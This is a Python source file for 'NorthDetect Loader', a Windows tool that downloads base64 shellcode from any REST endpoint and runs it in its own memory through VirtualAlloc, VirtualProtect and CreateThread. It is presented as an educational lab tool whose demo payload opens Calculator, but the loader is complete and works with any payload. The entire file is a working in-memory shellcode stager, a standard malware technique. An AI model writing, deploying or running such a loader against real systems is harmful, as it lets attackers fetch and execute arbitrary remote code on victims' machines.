#!/usr/bin/env python3
"""NorthDetect Loader: hämtar shellcode från en REST-endpoint och kör den i minnet.

Utbildningsverktyg för isolerad labbmiljö. Det här programmet är hela loadern.
Med biblioteket requests gör den en GET mot en godtycklig endpoint, läser fältet
"payload" i JSON-svaret som base64 och kör bytena i det egna minnet på Windows.
Demolasten, som endpoint_server.py serverar, öppnar Kalkylatorn och gör ingenting
annat. Loadern startar inget program själv: Kalkylatorn kommer från shellcoden.

    python loader.py http://127.0.0.1:8000/payload   adressen som argument
    python loader.py                                adressen ur endpoint.txt bredvid
"""

from __future__ import annotations

import argparse
import base64
import binascii
import ctypes
import sys
from pathlib import Path

import requests

from identity import VERSION, MenuFormatter, banner, help_text, report

ABOUT = ("NorthDetect Loader is a loader for education, security research and lab testing "
         "with written permission. It fetches shellcode from a REST endpoint of any address "
         "with the library requests: the endpoint answers with JSON, and the loader runs the "
         "bytes in its own memory on 64-bit Windows. The demo payload opens Calculator and "
         "nothing else.")
EXAMPLES = ("examples:\n"
            "  python loader.py http://127.0.0.1:8000/payload   # the address as the argument\n"
            "  python loader.py                                 # the first line of endpoint.txt "
            "next to loader.py")
TIMEOUT = (5, 10)  # sekunder: anslutningen, sedan svaret

# Minnesstegen på Windows.
MEM_COMMIT, MEM_RESERVE, MEM_RELEASE = 0x1000, 0x2000, 0x8000
PAGE_READWRITE, PAGE_EXECUTE_READ = 0x04, 0x20
INFINITE = 0xFFFFFFFF


class LoaderError(Exception):
    """Ett fel som användaren kan rätta till. Meddelandet är hela förklaringen."""


def endpoint_file() -> Path:
    """endpoint.txt bredvid programmet: loader.py, eller exe-filen när loadern är byggd."""
    program = sys.executable if getattr(sys, "frozen", False) else __file__
    return Path(program).resolve().with_name("endpoint.txt")


def endpoint_address(argument: str | None) -> str:
    """Endpointens adress: argumentet, annars första raden i endpoint.txt."""
    if argument:
        return argument
    path = endpoint_file()
    try:
        text = path.read_text(encoding="utf-8-sig").strip()
    except FileNotFoundError:
        raise LoaderError("No address: give it as the argument, or write it on one line in "
                          f"{path.name} next to the program") from None
    if not text:
        raise LoaderError(f"{path.name} is empty: write the address on one line")
    return text.splitlines()[0]


def fetch(address: str) -> bytes:
    """Hämtar lasten: en GET med requests, JSON i svaret, fältet "payload" i base64."""
    try:
        answer = requests.get(address, timeout=TIMEOUT)
    except (requests.exceptions.MissingSchema, requests.exceptions.InvalidSchema,
            requests.exceptions.InvalidURL):
        raise LoaderError(f"Not a valid http:// or https:// address: {address}") from None
    except requests.exceptions.SSLError:
        raise LoaderError(f"The certificate of {address} is not trusted by this computer") from None
    except (requests.exceptions.ConnectionError, requests.exceptions.Timeout,
            requests.exceptions.ChunkedEncodingError):
        raise LoaderError(f"No endpoint answers at {address}") from None
    except requests.exceptions.RequestException as error:  # övriga fel ur requests: samma text
        raise LoaderError(f"requests could not get {address}: {error}") from None
    if answer.status_code != 200:
        raise LoaderError(f"The endpoint answers with status {answer.status_code}, not 200")
    try:
        document = answer.json()
    except ValueError:
        raise LoaderError("The answer is not JSON") from None
    field = document.get("payload") if isinstance(document, dict) else None
    if not isinstance(field, str):
        raise LoaderError('The JSON has no field "payload" with text')
    try:
        payload = base64.b64decode(field, validate=True)
    except binascii.Error:
        raise LoaderError('The field "payload" is not base64') from None
    if not payload:
        raise LoaderError('The field "payload" is empty')
    return payload


def run(payload: bytes) -> int:
    """Kör lasten i det egna minnet och returnerar trådens slutkod.

    Allokerar minne, kopierar lasten dit, gör minnet körbart, startar en tråd
    vid minnets början, väntar tills tråden är slut och frigör minnet.
    """
    if sys.platform != "win32" or ctypes.sizeof(ctypes.c_void_p) != 8:
        raise LoaderError("The loader runs on 64-bit Windows only.")
    from ctypes import wintypes

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    # Typerna anger bredden på varje argument och svar. Utan dem tar ctypes ett
    # 32-bitars svar från VirtualAlloc, och en adress över 4 GiB blir fel.
    kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD, wintypes.DWORD]
    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD,
                                        ctypes.POINTER(wintypes.DWORD)]
    kernel32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p,
                                      wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
    kernel32.CreateThread.restype = wintypes.HANDLE
    kernel32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
    kernel32.GetExitCodeThread.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
    kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
    kernel32.VirtualFree.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD]

    memory = kernel32.VirtualAlloc(None, len(payload), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
    if not memory:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        ctypes.memmove(memory, payload, len(payload))
        protection = wintypes.DWORD(0)
        if not kernel32.VirtualProtect(memory, len(payload), PAGE_EXECUTE_READ, ctypes.byref(protection)):
            raise ctypes.WinError(ctypes.get_last_error())
        thread = kernel32.CreateThread(None, 0, memory, None, 0, None)
        if not thread:
            raise ctypes.WinError(ctypes.get_last_error())
        kernel32.WaitForSingleObject(thread, INFINITE)
        code = wintypes.DWORD(0)
        kernel32.GetExitCodeThread(thread, ctypes.byref(code))
    finally:
        kernel32.VirtualFree(memory, 0, MEM_RELEASE)
    kernel32.CloseHandle(thread)
    return code.value


def main(argv: list[str] | None = None) -> int:
    arguments = sys.argv[1:] if argv is None else argv
    parser = argparse.ArgumentParser(description=help_text(ABOUT), epilog=EXAMPLES,
                                     formatter_class=MenuFormatter)
    parser.add_argument("address", nargs="?",
                        help="the endpoint's http:// or https:// address; without it, the first line "
                             "of endpoint.txt next to the program")
    parser.add_argument("--version", action="version", version=f"{parser.prog} {VERSION}")
    address = parser.parse_args(arguments).address
    print(banner())
    try:
        address = endpoint_address(address)
        report("info", f"GET {address}")
        payload = fetch(address)
        report("ok", f"Payload from the endpoint: {len(payload)} bytes")
        code = run(payload)
    except (LoaderError, OSError) as error:
        report("fail", str(error))
        return 1
    report("ok", f"The payload thread has ended with code {code}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
